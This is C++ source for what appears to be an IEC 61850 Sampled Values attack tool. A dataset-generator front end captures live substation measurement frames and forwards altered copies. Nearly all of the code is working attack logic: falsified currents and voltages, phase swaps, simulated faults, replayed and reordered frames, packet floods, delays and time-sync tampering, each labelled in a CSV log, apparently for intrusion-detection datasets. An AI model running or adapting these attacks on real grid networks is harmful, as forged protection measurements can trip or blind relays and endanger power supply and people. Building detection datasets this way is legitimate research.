#define main sv_attacker_cli_main
#include "sv_attacker.cpp"
#undef main

struct DatasetStage {
    Scenario scenario;
    std::string mode;
    std::string label;
    double duration_sec;
    bool attack;
};

struct DatasetRuntime {
    std::deque<std::vector<uint8_t>> replay_buffer;
    std::vector<std::vector<uint8_t>> replay_snapshot;
    size_t replay_cursor = 0;
    bool replay_snapshot_taken = false;
    std::deque<std::pair<std::chrono::high_resolution_clock::time_point, std::vector<uint8_t>>> delay_queue;
    int synthetic_smp_cnt = 0;
    int dm_packet_counter = 0;
    std::vector<size_t> dm_channels = random_channel_subset();
};

std::string dataset_label(Scenario scenario, const std::string& mode) {
    std::string label = scenario_name(scenario);
    if (!mode.empty()) label += "_" + mode;
    return label;
}

std::vector<DatasetStage> build_dataset_schedule() {
    std::vector<DatasetStage> stages;
    stages.push_back({Scenario::NONE, "", "normal", 2.0, false});

    auto add_attack = [&](Scenario scenario, const std::string& mode = "") {
        stages.push_back({scenario, mode, dataset_label(scenario, mode), 0.5, true});
        stages.push_back({Scenario::NONE, "", "normal", 0.5, false});
    };

    for (const std::string& mode : {
             "scale", "offset", "negate", "noise", "zero", "force_max", "step",
             "ramp", "fake_sine", "phase_shift", "harmonic_injection",
             "phase_swap_ab", "phase_swap_ac", "fault_simulation"}) {
        add_attack(Scenario::DATA_MANIPULATION, mode);
    }

    add_attack(Scenario::REPLAY, "cycle");

    for (const std::string& mode : {"rollback", "jump", "zero", "random"}) {
        add_attack(Scenario::SEQUENCE_MANIPULATION, mode);
    }

    for (const std::string& mode : {"malformed_flood", "valid_sv_flood"}) {
        add_attack(Scenario::DENIAL_OF_SERVICE, mode);
    }

    add_attack(Scenario::FALSE_INJECTION);

    for (const std::string& mode : {"scale", "offset", "negate", "noise", "phase_shift"}) {
        add_attack(Scenario::MAN_IN_THE_MIDDLE, mode);
    }

    add_attack(Scenario::PACKET_FLOODING);
    add_attack(Scenario::DELAY, "fixed");
    add_attack(Scenario::TIME_SYNC_ATTACK);

    return stages;
}

double total_schedule_seconds(const std::vector<DatasetStage>& stages) {
    double total = 0.0;
    for (const auto& stage : stages) total += stage.duration_sec;
    return total;
}

void reset_stage_state(DatasetRuntime& rt, const DatasetStage& stage) {
    rt.dm_packet_counter = 0;
    rt.dm_channels = random_channel_subset();
    g_ramp_value = 0.0f;

    if (stage.scenario == Scenario::REPLAY) {
        rt.replay_snapshot.clear();
        rt.replay_cursor = 0;
        rt.replay_snapshot_taken = false;
    }

    if (stage.scenario != Scenario::DELAY) {
        rt.delay_queue.clear();
    }
}

void add_data_manipulation_frame(const DatasetStage& stage, const Config& cfg,
                                 DatasetRuntime& rt, const L2Fields& fields,
                                 std::vector<std::vector<uint8_t>>& out_frames,
                                 std::vector<float>& csv_samples,
                                 const std::vector<float>** csv_row_samples) {
    int smp_rate_val = fields.apdu.smpRate > 0 ? fields.apdu.smpRate : 4000;
    double phase_shift_rad = cfg.phase_shift_deg * M_PI / 180.0;
    auto base_samples = samples_from_fields(fields);

    std::vector<float> mutated_all;
    if (stage.mode == "phase_swap_ab") {
        mutated_all = base_samples;
        swap_phases(mutated_all, 0, 1);
        swap_phases(mutated_all, 4, 5);
    } else if (stage.mode == "phase_swap_ac") {
        mutated_all = base_samples;
        swap_phases(mutated_all, 0, 2);
        swap_phases(mutated_all, 4, 6);
    } else {
        mutated_all = mutate_samples(base_samples, stage.mode,
                                     rand_real(1.5, 3.0),
                                     rand_real(50.0, 100.0),
                                     rand_real(-1000.0, 1000.0),
                                     cfg.freq_hz,
                                     fields.apdu.smpCnt,
                                     smp_rate_val,
                                     phase_shift_rad,
                                     cfg.harmonic_frac);
    }

    std::vector<float> mutated = apply_selected_channels(base_samples, mutated_all, rt.dm_channels);
    auto frame = fields.frame;
    if (!patch_samples(frame, fields, mutated)) {
        frame = build_l2_frame_from_fields(fields, mutated, fields.apdu.smpCnt);
    }

    csv_samples = mutated;
    *csv_row_samples = &csv_samples;
    out_frames.push_back(std::move(frame));
    ++rt.dm_packet_counter;
}

void add_false_injection_frame(const L2Fields& fields,
                               std::vector<std::vector<uint8_t>>& out_frames,
                               std::vector<float>& csv_samples,
                               const std::vector<float>** csv_row_samples) {
    int smp_rate_val = fields.apdu.smpRate > 0 ? fields.apdu.smpRate : 80;
    double angle = 2.0 * M_PI * (fields.apdu.smpCnt % smp_rate_val) / smp_rate_val;
    float i_peak = 141.4f;
    float v_peak = 155563.0f;
    std::vector<float> sine_samples = {
        static_cast<float>(i_peak * std::sin(angle)),
        static_cast<float>(i_peak * std::sin(angle - 2.0943951023931953)),
        static_cast<float>(i_peak * std::sin(angle + 2.0943951023931953)),
        0.0f,
        static_cast<float>(v_peak * std::sin(angle)),
        static_cast<float>(v_peak * std::sin(angle - 2.0943951023931953)),
        static_cast<float>(v_peak * std::sin(angle + 2.0943951023931953)),
        0.0f
    };

    auto frame = fields.frame;
    bool patched = patch_samples(frame, fields, sine_samples);
    if (!patch_smp_synch(frame, fields, 1)) patched = false;
    if (!patched) {
        frame = build_l2_frame_from_fields(fields, sine_samples, fields.apdu.smpCnt,
                                           std::nullopt, 1);
    }

    csv_samples = sine_samples;
    *csv_row_samples = &csv_samples;
    out_frames.push_back(std::move(frame));
}

void add_dos_frames(const DatasetStage& stage, const Config& cfg, DatasetRuntime& rt,
                    std::vector<std::vector<uint8_t>>& out_frames) {
    int burst = rand_int(3, 20);
    for (int i = 0; i < burst; ++i) {
        if (stage.mode == "malformed_flood") {
            out_frames.push_back(build_malformed_frame(cfg));
        } else {
            std::vector<float> vals(8, random_choice(std::vector<float>{100.0f, 141.4f, 99999.0f}));
            out_frames.push_back(build_synthetic_frame(cfg.src_mac, cfg.dst_mac, cfg.app_id,
                                                       rt.synthetic_smp_cnt, vals,
                                                       SV_ETHERTYPE, cfg.sv_id, cfg.dat_set,
                                                       cfg.smp_rate));
            rt.synthetic_smp_cnt = (rt.synthetic_smp_cnt + 1) % SV_WRAP_DEFAULT;
        }
    }
}

void run_dataset_generator(const Config& cfg) {
    std::vector<DatasetStage> stages = build_dataset_schedule();
    double total_sec = total_schedule_seconds(stages);

    char errbuf[PCAP_ERRBUF_SIZE];
    pcap_t* forward_handle = pcap_open_live(cfg.forward_iface.c_str(), 65535, 1, 1, errbuf);
    if (!forward_handle) {
        std::cerr << "[error] failed to open forward device: " << errbuf << std::endl;
        return;
    }

    std::unique_ptr<CsvLogger> logger;
    if (cfg.enable_csv) logger = std::make_unique<CsvLogger>(cfg.csv_path, cfg.csv_queue_size);

    pcap_t* capture_handle = open_capture_handle(cfg.capture_iface, errbuf);
    if (!capture_handle) {
        std::cerr << "[error] failed to open capture device: " << errbuf << std::endl;
        pcap_close(forward_handle);
        return;
    }

    std::cout << "[dataset] continuous run: initial normal=2s, attack=0.5s, normal gap=0.5s\n";
    std::cout << "[dataset] stages=" << stages.size() << " total=" << total_sec << "s\n";
    std::cout << "[dataset] capture=" << cfg.capture_iface << "\n";
    std::cout << "[dataset] forward=" << cfg.forward_iface << "\n";
    if (cfg.enable_csv) std::cout << "[dataset] csv=" << cfg.csv_path << "\n";

    DatasetRuntime rt;
    rt.synthetic_smp_cnt = cfg.smp_cnt;
    size_t stage_index = 0;
    auto start = std::chrono::high_resolution_clock::now();
    auto stage_start = start;
    auto last_status = start;
    uint64_t captured = 0, forwarded = 0, dropped = 0, parse_errors = 0;
    reset_stage_state(rt, stages[stage_index]);
    std::cout << "[dataset] stage 0/" << (stages.size() - 1) << " " << stages[stage_index].label << "\n";

    while (stage_index < stages.size()) {
        auto now = std::chrono::high_resolution_clock::now();
        double stage_elapsed = std::chrono::duration<double>(now - stage_start).count();
        if (stage_elapsed >= stages[stage_index].duration_sec) {
            ++stage_index;
            if (stage_index >= stages.size()) break;
            stage_start = now;
            reset_stage_state(rt, stages[stage_index]);
            std::cout << "[dataset] stage " << stage_index << "/" << (stages.size() - 1)
                      << " " << stages[stage_index].label << "\n";
            continue;
        }

        struct pcap_pkthdr* pkt_header = nullptr;
        const uint8_t* pkt_data = nullptr;
        int res = pcap_next_ex(capture_handle, &pkt_header, &pkt_data);
        if (res <= 0 || !pkt_header || !pkt_data || pkt_header->caplen == 0) continue;
        if (!is_sv_packet(pkt_data, pkt_header->caplen)) continue;
        ++captured;

        L2Fields fields;
        if (!parse_l2_fields(pkt_data, pkt_header->caplen, fields, true)) {
            ++parse_errors;
            continue;
        }
        if (fields.app_id != TARGET_SV_APP_ID) {
            ++dropped;
            continue;
        }

        const DatasetStage& stage = stages[stage_index];
        std::vector<std::vector<uint8_t>> out_frames;
        const std::vector<float>* csv_row_samples = &fields.apdu.samples;
        std::vector<float> mutated_samples_for_csv;

        if (!stage.attack) {
            rt.replay_buffer.push_back(fields.frame);
            if (rt.replay_buffer.size() > 500) rt.replay_buffer.pop_front();
            out_frames.push_back(fields.frame);
        } else if (stage.scenario == Scenario::DATA_MANIPULATION) {
            add_data_manipulation_frame(stage, cfg, rt, fields, out_frames,
                                        mutated_samples_for_csv, &csv_row_samples);
        } else if (stage.scenario == Scenario::REPLAY) {
            if (!rt.replay_snapshot_taken && !rt.replay_buffer.empty()) {
                rt.replay_snapshot.assign(rt.replay_buffer.begin(), rt.replay_buffer.end());
                rt.replay_cursor = 0;
                rt.replay_snapshot_taken = true;
            }
            if (rt.replay_snapshot_taken) {
                std::vector<uint8_t> replay_frame = rt.replay_snapshot[rt.replay_cursor];
                rt.replay_cursor = (rt.replay_cursor + 1) % rt.replay_snapshot.size();
                out_frames.push_back(std::move(replay_frame));
            } else {
                ++dropped;
                continue;
            }
        } else if (stage.scenario == Scenario::SEQUENCE_MANIPULATION) {
            int cur = (std::max)(0, fields.apdu.smpCnt);
            int next = cur;
            if (stage.mode == "rollback") next = (cur - rollback_offset + SV_WRAP_DEFAULT) % SV_WRAP_DEFAULT;
            else if (stage.mode == "jump") next = (cur + rand_int(50, 500)) % SV_WRAP_DEFAULT;
            else if (stage.mode == "zero") next = 0;
            else if (stage.mode == "random") next = rand_int(0, SV_WRAP_DEFAULT - 1);
            auto frame = fields.frame;
            if (!patch_smp_cnt(frame, fields, next)) {
                frame = build_l2_frame_from_fields(fields, samples_from_fields(fields), next);
            }
            out_frames.push_back(std::move(frame));
        } else if (stage.scenario == Scenario::DENIAL_OF_SERVICE) {
            add_dos_frames(stage, cfg, rt, out_frames);
        } else if (stage.scenario == Scenario::FALSE_INJECTION) {
            add_false_injection_frame(fields, out_frames, mutated_samples_for_csv, &csv_row_samples);
        } else if (stage.scenario == Scenario::MAN_IN_THE_MIDDLE) {
            auto samples = mutate_samples(samples_from_fields(fields), stage.mode,
                                          rand_real(0.7, 1.3),
                                          rand_real(-50.0, 50.0),
                                          rand_real(-1000.0, 1000.0),
                                          cfg.freq_hz,
                                          fields.apdu.smpCnt,
                                          fields.apdu.smpRate > 0 ? fields.apdu.smpRate : 4000,
                                          cfg.phase_shift_deg * M_PI / 180.0,
                                          cfg.harmonic_frac);
            auto frame = fields.frame;
            if (!patch_samples(frame, fields, samples)) {
                frame = build_l2_frame_from_fields(fields, samples, fields.apdu.smpCnt);
            }
            mutated_samples_for_csv = samples;
            csv_row_samples = &mutated_samples_for_csv;
            out_frames.push_back(std::move(frame));
        } else if (stage.scenario == Scenario::PACKET_FLOODING) {
            out_frames.push_back(fields.frame);
            int burst = rand_int(4, 12);
            for (int i = 1; i <= burst; ++i) {
                int cnt = (fields.apdu.smpCnt + i) % SV_WRAP_DEFAULT;
                auto dup = fields.frame;
                if (!patch_smp_cnt(dup, fields, cnt)) {
                    dup = build_l2_frame_from_fields(fields, samples_from_fields(fields), cnt);
                }
                out_frames.push_back(std::move(dup));
            }
        } else if (stage.scenario == Scenario::DELAY) {
            rt.delay_queue.emplace_back(std::chrono::high_resolution_clock::now() +
                                            std::chrono::milliseconds(cfg.delay_ms),
                                        fields.frame);
            auto release_now = std::chrono::high_resolution_clock::now();
            while (!rt.delay_queue.empty() && rt.delay_queue.front().first <= release_now) {
                out_frames.push_back(rt.delay_queue.front().second);
                rt.delay_queue.pop_front();
            }
            if (out_frames.empty()) {
                ++dropped;
                continue;
            }
        } else if (stage.scenario == Scenario::TIME_SYNC_ATTACK) {
            auto frame = fields.frame;
            int synch = 0;
            if (!patch_smp_synch(frame, fields, synch)) {
                frame = build_l2_frame_from_fields(fields, samples_from_fields(fields),
                                                   fields.apdu.smpCnt, std::nullopt, synch);
            }
            patch_refr_tm(frame, fields, rand_int(1, 2), true);
            out_frames.push_back(std::move(frame));
        }

        for (const auto& frame : out_frames) {
            CsvRow row;
            if (!make_csv_row_from_packet(frame.data(), frame.size(), stage.label, row)) {
                row = make_csv_row(fields, stage.label, *csv_row_samples);
            }
            if (send_frame(forward_handle, frame, logger.get(), row)) ++forwarded;
            else ++dropped;
        }

        now = std::chrono::high_resolution_clock::now();
        if (now - last_status >= std::chrono::seconds(2)) {
            double elapsed = std::chrono::duration<double>(now - start).count();
            std::cout << "[dataset] t=" << std::fixed << std::setprecision(1) << elapsed
                      << "/" << total_sec << "s stage=" << stage.label
                      << " captured=" << captured
                      << " forwarded=" << forwarded
                      << " dropped=" << dropped
                      << " parse_errors=" << parse_errors << "\n";
            last_status = now;
        }
    }

    pcap_close(capture_handle);
    pcap_close(forward_handle);
    if (logger) {
        logger->stop();
        std::cout << "[csv] queued=" << logger->get_queued_count()
                  << " logged=" << logger->get_logged_count()
                  << " csv_dropped=" << logger->get_dropped_count()
                  << " file=" << cfg.csv_path << "\n";
    }
    std::cout << "[dataset] complete: captured=" << captured
              << " forwarded=" << forwarded
              << " dropped=" << dropped
              << " parse_errors=" << parse_errors << "\n";
}

void print_dataset_usage() {
    std::cout << "Usage: dataset_generator [options]\n"
              << "  --iface <device>           Capture interface\n"
              << "  --forward-iface <device>   Forward/transmit interface\n"
              << "  --packet-csv <path>        CSV output path (default: sv_dataset.csv)\n"
              << "  --csv-queue-size <n>       Max queued CSV packets; 0 means unlimited\n"
              << "  --delay-ms <n>             Delay attack latency (default: 50)\n"
              << "  --src-mac <mac>            Source MAC for generated DoS frames\n"
              << "  --dst-mac <mac>            Destination MAC for generated DoS frames\n"
              << "  --list-interfaces          Print Npcap interfaces\n";
}

int main(int argc, char* argv[]) {
    Config cfg;
    cfg.csv_path = "sv_dataset.csv";
    cfg.enable_csv = true;

    for (int i = 1; i < argc; ++i) {
        std::string arg = argv[i];
        if (arg == "--iface" && i + 1 < argc) cfg.capture_iface = argv[++i];
        else if (arg == "--forward-iface" && i + 1 < argc) cfg.forward_iface = argv[++i];
        else if (arg == "--packet-csv" && i + 1 < argc) cfg.csv_path = argv[++i];
        else if (arg == "--csv-queue-size" && i + 1 < argc) cfg.csv_queue_size = static_cast<size_t>(std::stoull(argv[++i]));
        else if (arg == "--delay-ms" && i + 1 < argc) cfg.delay_ms = std::stoi(argv[++i]);
        else if (arg == "--src-mac" && i + 1 < argc) cfg.src_mac = argv[++i];
        else if (arg == "--dst-mac" && i + 1 < argc) cfg.dst_mac = argv[++i];
        else if (arg == "--list-interfaces") {
            return sv_attacker_cli_main(argc, argv);
        } else if (arg == "--help" || arg == "-h") {
            print_dataset_usage();
            return 0;
        }
    }

    run_dataset_generator(cfg);
    return 0;
}
























#include <algorithm>
#include <array>
#include <atomic>
#include <chrono>
#include <cmath>
#include <condition_variable>
#include <cstdint>
#include <cstring>
#include <ctime>
#include <deque>
#include <fstream>
#include <iomanip>
#include <iostream>
#include <memory>
#include <mutex>
#include <optional>
#include <pcap.h>
#include <queue>
#include <random>
#include <sstream>
#include <string>
#include <thread>
#include <vector>

#ifdef _WIN32
#include <winsock2.h>
#pragma comment(lib, "ws2_32.lib")
#else
#include <arpa/inet.h>
#include <netinet/in.h>
#include <sys/socket.h>
#endif

constexpr uint16_t SV_ETHERTYPE = 0x88BA;
constexpr uint16_t VLAN_ETHERTYPE = 0x8100;
constexpr size_t CSV_BATCH_SIZE = 2000;
constexpr size_t DEFAULT_CSV_QUEUE_SIZE = 250000;
constexpr int SV_WRAP_DEFAULT = 4000;
constexpr int PCAP_CAPTURE_BUFFER_SIZE = 64 * 1024 * 1024;
constexpr uint16_t TARGET_SV_APP_ID = 0x4001;
constexpr const char* SV_BPF_FILTER =
    "(ether[12:2] = 0x88ba and ether[14:2] = 0x4001) or "
    "(ether[12:2] = 0x8100 and ether[16:2] = 0x88ba and ether[18:2] = 0x4001)";
const double M_PI = 3.14159265358979323846;
int rollback_offset = 100;

enum class Scenario {
    NONE,
    EAVESDROPPING,
    DATA_MANIPULATION,
    DENIAL_OF_SERVICE,
    FALSE_INJECTION,
    REPLAY,
    MAN_IN_THE_MIDDLE,
    PACKET_FLOODING,
    MSG_SUPPRESSION,
    TIME_SYNC_ATTACK,
    SEQUENCE_MANIPULATION,
    MAC_ARP_FLOODING,
    DELAY,
};

const std::array<std::string, 8> CHANNEL_NAMES = {
    "Ia_A", "Ib_A", "Ic_A", "In_A", "Va_V", "Vb_V", "Vc_V", "Vn_V"
};

std::mt19937& rng() {
    static thread_local std::mt19937 gen{std::random_device{}()};
    return gen;
}

int rand_int(int lo, int hi) {
    return std::uniform_int_distribution<int>(lo, hi)(rng());
}

double rand_real(double lo, double hi) {
    return std::uniform_real_distribution<double>(lo, hi)(rng());
}

template <typename T>
const T& random_choice(const std::vector<T>& values) {
    return values[static_cast<size_t>(rand_int(0, static_cast<int>(values.size()) - 1))];
}

std::string random_data_manipulation_mode() {
    static const std::vector<std::string> modes = {
        "scale", "offset", "zero", "negate", "noise", "force_max",
        "fault_simulation",  "step", "ramp", "fake_sine",
        "phase_shift", "harmonic_injection", "phase_swap_ab", "phase_swap_ac"
    };
    return random_choice(modes);
}

std::vector<size_t> random_channel_subset() {
    std::vector<size_t> indices = {0, 1, 2, 3,4, 5, 6,7}; // exclude neutrals for more impactful mutations
    std::shuffle(indices.begin(), indices.end(), rng());
    indices.resize(static_cast<size_t>(rand_int(4, static_cast<int>(indices.size()))));
    std::sort(indices.begin(), indices.end());
    return indices;
}

std::vector<float> apply_selected_channels(const std::vector<float>& base_samples,
                                           const std::vector<float>& mutated_samples,
                                           const std::vector<size_t>& affected_channels) {
    std::vector<float> out = base_samples;
    out.resize(8, 0.0f);
    for (size_t idx : affected_channels) {
        if (idx < out.size() && idx < mutated_samples.size()) out[idx] = mutated_samples[idx];
    }
    return out;
}

std::string channel_subset_string(const std::vector<size_t>& affected_channels) {
    std::ostringstream ss;
    for (size_t i = 0; i < affected_channels.size(); ++i) {
        if (i) ss << ",";
        size_t idx = affected_channels[i];
        ss << (idx < CHANNEL_NAMES.size() ? CHANNEL_NAMES[idx] : std::to_string(idx));
    }
    return ss.str();
}

std::string scenario_name(Scenario scenario) {
    switch (scenario) {
        case Scenario::NONE: return "none";
        case Scenario::EAVESDROPPING: return "eavesdropping";
        case Scenario::DATA_MANIPULATION: return "data_manipulation";
        case Scenario::DENIAL_OF_SERVICE: return "denial_of_service";
        case Scenario::FALSE_INJECTION: return "false_injection";
        case Scenario::REPLAY: return "replay";
        case Scenario::MAN_IN_THE_MIDDLE: return "man_in_the_middle";
        case Scenario::PACKET_FLOODING: return "packet_flooding";
        case Scenario::MSG_SUPPRESSION: return "msg_suppression";
        case Scenario::TIME_SYNC_ATTACK: return "time_sync_attack";
        case Scenario::SEQUENCE_MANIPULATION: return "sequence_manipulation";
        case Scenario::MAC_ARP_FLOODING: return "mac_arp_flooding";
        case Scenario::DELAY: return "delay";
    }
    return "none";
}

std::optional<Scenario> parse_scenario(const std::string& value) {
    std::string s = value;
    std::transform(s.begin(), s.end(), s.begin(), [](unsigned char c) { return static_cast<char>(std::tolower(c)); });
    std::replace(s.begin(), s.end(), '-', '_');
    for (Scenario scenario : {
             Scenario::NONE, Scenario::EAVESDROPPING, Scenario::DATA_MANIPULATION,
             Scenario::DENIAL_OF_SERVICE, Scenario::FALSE_INJECTION, Scenario::REPLAY,
             Scenario::MAN_IN_THE_MIDDLE, Scenario::PACKET_FLOODING, Scenario::MSG_SUPPRESSION,
             Scenario::TIME_SYNC_ATTACK, Scenario::SEQUENCE_MANIPULATION,
             Scenario::MAC_ARP_FLOODING, Scenario::DELAY}) {
        if (s == scenario_name(scenario)) return scenario;
    }
    return std::nullopt;
}

Scenario random_attack() {
    static const std::vector<Scenario> attacks = {
        Scenario::NONE, Scenario::EAVESDROPPING, Scenario::DATA_MANIPULATION,
        Scenario::DENIAL_OF_SERVICE, Scenario::FALSE_INJECTION, Scenario::REPLAY,
        Scenario::MAN_IN_THE_MIDDLE, Scenario::PACKET_FLOODING, Scenario::MSG_SUPPRESSION,
        Scenario::TIME_SYNC_ATTACK, Scenario::SEQUENCE_MANIPULATION,
        Scenario::MAC_ARP_FLOODING, Scenario::DELAY
    };
    return random_choice(attacks);
}

std::string mac_to_string(const uint8_t* ptr) {
    char buf[18];
    snprintf(buf, sizeof(buf), "%02x:%02x:%02x:%02x:%02x:%02x",
             ptr[0], ptr[1], ptr[2], ptr[3], ptr[4], ptr[5]);
    return buf;
}

std::array<uint8_t, 6> mac_from_string(const std::string& mac) {
    std::array<uint8_t, 6> out{};
    unsigned int b[6] = {};
    if (sscanf(mac.c_str(), "%x:%x:%x:%x:%x:%x", &b[0], &b[1], &b[2], &b[3], &b[4], &b[5]) == 6) {
        for (size_t i = 0; i < out.size(); ++i) out[i] = static_cast<uint8_t>(b[i] & 0xFF);
    }
    return out;
}

std::array<uint8_t, 6> random_mac() {
    return {0x02, static_cast<uint8_t>(rand_int(0, 0x7f)), static_cast<uint8_t>(rand_int(0, 255)),
            static_cast<uint8_t>(rand_int(0, 255)), static_cast<uint8_t>(rand_int(0, 255)),
            static_cast<uint8_t>(rand_int(0, 255))};
}

uint16_t read_u16(const std::vector<uint8_t>& data, size_t offset) {
    return static_cast<uint16_t>((data[offset] << 8) | data[offset + 1]);
}

uint32_t read_u32(const uint8_t* data, size_t len) {
    uint32_t value = 0;
    for (size_t i = 0; i < len; ++i) value = (value << 8) | data[i];
    return value;
}

void write_u16(std::vector<uint8_t>& out, uint16_t value) {
    out.push_back(static_cast<uint8_t>((value >> 8) & 0xFF));
    out.push_back(static_cast<uint8_t>(value & 0xFF));
}

void write_u32(std::vector<uint8_t>& out, uint32_t value) {
    out.push_back(static_cast<uint8_t>((value >> 24) & 0xFF));
    out.push_back(static_cast<uint8_t>((value >> 16) & 0xFF));
    out.push_back(static_cast<uint8_t>((value >> 8) & 0xFF));
    out.push_back(static_cast<uint8_t>(value & 0xFF));
}

std::string hex_string(const uint8_t* data, size_t len) {
    std::ostringstream ss;
    ss << std::hex << std::setfill('0');
    for (size_t i = 0; i < len; ++i) {
        if (i) ss << ' ';
        ss << std::setw(2) << static_cast<int>(data[i]);
    }
    return ss.str();
}

std::string csv_escape(const std::string& value) {
    if (value.find_first_of(",\"\n\r") == std::string::npos) return value;
    std::string out = "\"";
    for (char c : value) out += (c == '"') ? "\"\"" : std::string(1, c);
    out += '"';
    return out;
}

struct CsvRow {
    std::string source, destination, type, appId, length, svID, datSet;
    std::string smpCnt, confRev, refrTm, smpSynch, smpRate;
    std::array<std::string, 8> channels{};
    uint8_t refrTmQuality = 0;
    double forwardTime = 0.0;
    std::string attack;
};

struct CsvPacket {
    CsvRow row;  // fully built row at capture time — no re-parse needed
};

struct L2Fields;
bool parse_l2_fields(const uint8_t* pkt_data, size_t len, L2Fields& fields, bool decode_for_csv = false);
CsvRow make_csv_row(const L2Fields& fields, const std::string& attack);
CsvRow make_csv_row(const L2Fields& fields, const std::string& attack,
                    const std::vector<float>& samples);
bool make_csv_row_from_packet(const uint8_t* data, size_t len, const std::string& attack, CsvRow& row);

void write_csv_row(std::ofstream& file, const CsvRow& row) {
    file << csv_escape(row.source) << "," << csv_escape(row.destination) << "," << row.type << ","
         << row.appId << "," << row.length << "," << csv_escape(row.svID) << "," << csv_escape(row.datSet) << ","
         << row.smpCnt << "," << row.confRev << "," << csv_escape(row.refrTm) << ","<< static_cast<int>(row.refrTmQuality) << ","
         << row.smpSynch << "," << row.smpRate << ",";
    for (const auto& channel : row.channels) file << channel << ",";
    file << std::fixed << std::setprecision(9)
     << row.forwardTime << ","
     << csv_escape(row.attack)
     << "\n";
}


class CsvLogger {
private:
    std::queue<CsvPacket> queue_;
    std::mutex mutex_;
    std::condition_variable cv_;
    std::atomic<bool> stop_flag_{false};
    std::thread writer_thread_;
    std::string csv_path_;
    size_t queue_limit_ = DEFAULT_CSV_QUEUE_SIZE;
    std::atomic<uint64_t> logged_count_{0};
    std::atomic<uint64_t> queued_count_{0};
    std::atomic<uint64_t> dropped_count_{0};

    void background_writer() {
        std::ofstream file(csv_path_, std::ios::app);
        if (!file.is_open()) {
            std::cerr << "[csv] failed to open " << csv_path_ << std::endl;
            return;
        }
        file << "source,destination,type,appId,length,svID,datSet,smpCnt,confRev,refrTm,refrTmQuality,smpSynch,smpRate,"
             << "Ia_A,Ib_A,Ic_A,In_A,Va_V,Vb_V,Vc_V,Vn_V,forwardTime,attack\n";
        file.flush();

        std::vector<CsvPacket> batch;
        while (!stop_flag_ || !queue_.empty()) {
            {
                std::unique_lock<std::mutex> lock(mutex_);
                cv_.wait(lock, [&] { return stop_flag_ || !queue_.empty(); });
                while (!queue_.empty() && batch.size() < CSV_BATCH_SIZE) {
                    batch.push_back(std::move(queue_.front()));
                    queue_.pop();
                }
            }

            if (!batch.empty()) {
                for (const auto& packet : batch) {
                    write_csv_row(file, packet.row);
                    ++logged_count_;
                }
                file.flush();
                batch.clear();
            }
        }
    }

public:
    explicit CsvLogger(const std::string& path, size_t queue_limit = DEFAULT_CSV_QUEUE_SIZE)
        : csv_path_(path), queue_limit_(queue_limit) {
        std::ofstream(csv_path_, std::ios::trunc).close();
        writer_thread_ = std::thread(&CsvLogger::background_writer, this);
    }

    ~CsvLogger() {
        stop();
    }

    void stop() {
        if (stop_flag_) return;
        stop_flag_ = true;
        cv_.notify_all();
        if (writer_thread_.joinable()) writer_thread_.join();
    }

    void log_frame(const CsvRow& row) {
        CsvPacket packet;
        packet.row = row;
        {
            std::lock_guard<std::mutex> lock(mutex_);
            if (queue_limit_ > 0 && queue_.size() >= queue_limit_) {
                ++dropped_count_;
                return;
            }
            queue_.push(std::move(packet));
            ++queued_count_;
        }
        cv_.notify_one();
    }

    uint64_t get_logged_count() const { return logged_count_; }
    uint64_t get_queued_count() const { return queued_count_; }
    uint64_t get_dropped_count() const { return dropped_count_; }
};

struct SvDecoded {
    std::string svID = "N/A";
    std::string datSet = "N/A";
    double refrTm = -1.0;
    std::vector<uint8_t> refrTm_bytes;
    int noASDU = -1;
    int smpCnt = -1;
    int confRev = -1;
    int smpSynch = -1;
    int smpRate = -1;
    size_t smpCnt_offset = 0;
    size_t smpCnt_len = 0;
    size_t smpSynch_offset = 0;
    size_t smpSynch_len = 0;
    size_t seqData_offset = 0;
    size_t seqData_len = 0;
    uint8_t timeQuality = 0;
    std::vector<float> samples;
    std::vector<uint32_t> qualities;
};

struct L2Fields {
    std::vector<uint8_t> frame;
    std::string dst_mac;
    std::string src_mac;
    uint16_t ethertype = 0;
    uint16_t vlan_tag = 0;
    bool has_vlan = false;
    size_t header_offset = 14;
    uint16_t app_id = TARGET_SV_APP_ID;
    uint16_t pdu_len = 0;
    uint16_t reserved1 = 0;
    uint16_t reserved2 = 0;
    SvDecoded apdu;
};

L2Fields replay_csv_fields;
bool replay_csv_valid = false;
bool read_ber_length(const std::vector<uint8_t>& data, size_t& offset, size_t& length) {
    if (offset >= data.size()) return false;
    uint8_t first = data[offset++];
    if (first < 0x80) {
        length = first;
        return true;
    }
    size_t count = first & 0x7F;
    if (count == 0 || offset + count > data.size()) return false;
    length = 0;
    for (size_t i = 0; i < count; ++i) length = (length << 8) | data[offset++];
    return true;
}

void write_ber_length(std::vector<uint8_t>& out, size_t length) {
    if (length <= 0x7F) {
        out.push_back(static_cast<uint8_t>(length));
    } else if (length <= 0xFF) {
        out.push_back(0x81);
        out.push_back(static_cast<uint8_t>(length));
    } else {
        out.push_back(0x82);
        write_u16(out, static_cast<uint16_t>(length));
    }
}

void tlv_write(std::vector<uint8_t>& out, uint8_t tag, const std::vector<uint8_t>& value) {
    out.push_back(tag);
    write_ber_length(out, value.size());
    out.insert(out.end(), value.begin(), value.end());
}

std::vector<uint8_t> str_bytes(const std::string& value) {
    return std::vector<uint8_t>(value.begin(), value.end());
}

std::string timestamp_string(const uint8_t* value, size_t len) {
    if (len != 8) return hex_string(value, len);
    uint32_t seconds = read_u32(value, 4);
    uint32_t fraction24 = read_u32(value + 4, 3);
    uint32_t nanoseconds = static_cast<uint32_t>((static_cast<uint64_t>(fraction24) * 1000000000ULL) >> 24);
    std::time_t tt = static_cast<std::time_t>(seconds);
    std::tm tm_buf{};
#ifdef _WIN32
    gmtime_s(&tm_buf, &tt);
#else
    gmtime_r(&tt, &tm_buf);
#endif
    char base[64];
    std::strftime(base, sizeof(base), "%B %d, %Y %H:%M:%S", &tm_buf);
    char out[96];
    snprintf(out, sizeof(out), "%s.%09u UTC", base, nanoseconds);
    return out;
}

double timestamp_float(const uint8_t* value, size_t len) {
    if (len != 8) return -1.0;
    uint32_t seconds = read_u32(value, 4);
    uint32_t fraction24 = read_u32(value + 4, 3);
    return static_cast<double>(seconds) + (static_cast<double>(fraction24) / 16777216.0);
}

double current_timestamp_float() {
    using namespace std::chrono;
    auto now = system_clock::now();
    auto since_epoch = now.time_since_epoch();
    return duration<double>(since_epoch).count();
}

float read_float_be(const uint8_t* p) {
    uint32_t raw = (static_cast<uint32_t>(p[0]) << 24) | (static_cast<uint32_t>(p[1]) << 16) |
                   (static_cast<uint32_t>(p[2]) << 8) | static_cast<uint32_t>(p[3]);
    float value = 0.0f;
    std::memcpy(&value, &raw, sizeof(value));
    return value;
}

